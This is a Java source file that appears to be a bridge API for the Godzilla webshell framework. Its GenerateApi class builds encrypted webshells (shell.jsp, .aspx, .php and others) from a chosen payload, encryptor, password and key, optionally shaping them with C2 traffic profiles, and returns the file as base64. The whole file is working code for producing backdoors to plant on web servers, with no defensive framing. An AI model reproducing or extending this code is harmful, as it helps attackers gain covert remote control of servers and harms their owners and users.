package gz.bridge;

import core.ApplicationContext;
import core.imp.Cryption;
import core.c2profile.C2ProfileContext;
import core.c2profile.C2ProfileLoader;
import core.c2profile.c2annotation.C2ProfileTemplate;
import core.c2profile.template.AbstractTemplate;
import java.lang.reflect.Constructor;
import java.util.Arrays;
import java.util.HashMap;
import java.util.LinkedList;
import java.util.LinkedHashMap;
import java.util.Map;
import util.TemplateEx;

/** 一次性 shell 生成，覆盖普通加密器与内置默认 C2Profile。 */
public final class GenerateApi {
    private GenerateApi() {}

    public static Map<String, Object> generate(Map<String, Object> req) {
        RuntimeAdapter.init();
        String payload = Dto.str(req, "payload");
        String cryptionName = Dto.str(req, "cryption");
        String pass = Dto.str(req, "pass");
        String secretKey = Dto.str(req, "secretKey");
        String suffix = Dto.str(req, "suffix");
        String c2ProfileName = Dto.str(req, "c2ProfileName");
        String c2ProfileYaml = Dto.str(req, "c2ProfileYaml");

        if (payload.length() == 0 || cryptionName.length() == 0) {
            throw Dto.bad("payload 与 cryption 必填");
        }
        if (pass.length() == 0 || secretKey.length() == 0) {
            throw Dto.bad("pass 与 secretKey 必填");
        }
        if (!OptionsApi.isValidCombo(payload, cryptionName)) {
            throw Dto.bad("cryption 不属于该 payload");
        }

        Cryption cryption = ApplicationContext.getCryption(payload, cryptionName);
        if (cryption == null) {
            throw Dto.bad("无法创建加密器");
        }

        boolean c2 = OptionsApi.isC2(payload, cryptionName);
        byte[] data;
        String selectedSuffix = suffix;
        if (c2) {
            if (c2ProfileYaml.length() == 0) {
                if (OptionsApi.DEFAULT_C2_PROFILE.equals(c2ProfileName)) {
                    c2ProfileYaml = RuntimeAdapter.defaultC2ProfileYaml();
                } else if (c2ProfileName.length() > 0) {
                    c2ProfileYaml = ApplicationContext.getC2Profile(c2ProfileName);
                }
                if (c2ProfileYaml == null || c2ProfileYaml.length() == 0) {
                    throw Dto.bad("C2 加密器必须提供有效的 c2ProfileName 或 c2ProfileYaml");
                }
            }
            Map<String, Object> c2Result = generateC2(payload, cryption, c2ProfileYaml, suffix);
            data = (byte[]) c2Result.get("bytes");
            selectedSuffix = (String) c2Result.get("suffix");
        } else {
            RuntimeAdapter.injectProperties(cryption, suffix);
            try {
                data = cryption.generate(pass, secretKey);
            } catch (Throwable e) {
                throw Dto.bad("生成失败，请检查参数");
            }
            if (data == null || data.length == 0) {
                throw Dto.bad("加密器未生成有效内容");
            }
            String generatedSuffix = cryption.getSuffix();
            if (selectedSuffix.length() == 0 && generatedSuffix != null) {
                selectedSuffix = generatedSuffix.split(";")[0].trim();
            }
        }

        String ext = cleanExt(selectedSuffix);
        Map<String, Object> result = new LinkedHashMap<String, Object>();
        result.put("format", c2 ? "C2" : "SHELL");
        result.put("payload", payload);
        result.put("cryption", cryptionName);
        result.put("bytes", data.length);
        result.put("filename", "shell." + ext);
        result.put("suffix", ext);
        result.put("contentBase64", Dto.encodeBase64(data));
        return result;
    }

    private static Map<String, Object> generateC2(String payload, Cryption cryption, String yaml, String requestedSuffix) {
        Object profileContext;
        try {
            profileContext = C2ProfileLoader.loadC2Profile(yaml, payload).getC2ProfileContext();
        } catch (Throwable e) {
            throw Dto.bad("C2Profile 解析失败");
        }

        LinkedList<Class> templates = C2ProfileContext.listC2ProfileTemplate(payload);
        if (templates == null || templates.isEmpty()) {
            throw Dto.bad("没有可用的 C2 生成模板");
        }
        Class<?> templateClass = null;
        String selectedSuffix = requestedSuffix;
        for (Class<?> candidate : templates) {
            C2ProfileTemplate annotation = candidate.getAnnotation(C2ProfileTemplate.class);
            if (annotation == null) continue;
            if (selectedSuffix.length() > 0 && Arrays.asList(annotation.supportType()).contains(selectedSuffix)) {
                templateClass = candidate;
                break;
            }
            if (templateClass == null) {
                templateClass = candidate;
                if (selectedSuffix.length() == 0) selectedSuffix = annotation.supportType()[0];
            }
        }
        if (templateClass == null) {
            throw Dto.bad("未找到匹配的 C2 生成模板");
        }
        if (selectedSuffix.length() == 0) {
            C2ProfileTemplate annotation = templateClass.getAnnotation(C2ProfileTemplate.class);
            selectedSuffix = annotation.supportType()[0];
        }

        AbstractTemplate template;
        try {
            Constructor<?> constructor = templateClass.getConstructor(
                    C2ProfileContext.class, String.class, String.class, HashMap.class);
            template = (AbstractTemplate) constructor.newInstance(
                    profileContext, payload, selectedSuffix, new HashMap<String, Object>());
        } catch (Throwable e) {
            throw Dto.bad("C2 模板初始化失败");
        }
        RuntimeAdapter.injectProperties(template, selectedSuffix);

        byte[] shell;
        try {
            shell = template.generate();
        } catch (Throwable e) {
            throw Dto.bad("C2 模板生成失败");
        }
        if (shell == null || shell.length == 0) {
            throw Dto.bad("C2 模板未生成有效内容");
        }
        if ("jsp".equals(selectedSuffix) || "jspx".equals(selectedSuffix)
                || "aspx".equals(selectedSuffix) || "php".equals(selectedSuffix)) {
            try {
                shell = TemplateEx.run(new String(shell)).getBytes("UTF-8");
            } catch (Exception e) {
                throw Dto.bad("C2 模板转义失败");
            }
        }
        Map<String, Object> result = new LinkedHashMap<String, Object>();
        result.put("bytes", shell);
        result.put("suffix", selectedSuffix);
        return result;
    }

    private static String cleanExt(String suffix) {
        if (suffix == null || suffix.trim().length() == 0) return "bin";
        String value = suffix.trim();
        int dot = value.lastIndexOf('.');
        if (dot >= 0 && dot < value.length() - 1) value = value.substring(dot + 1);
        value = value.replace("..", ".").replace("/", "").replace("\\", "");
        return value.length() == 0 ? "bin" : value;
    }
}
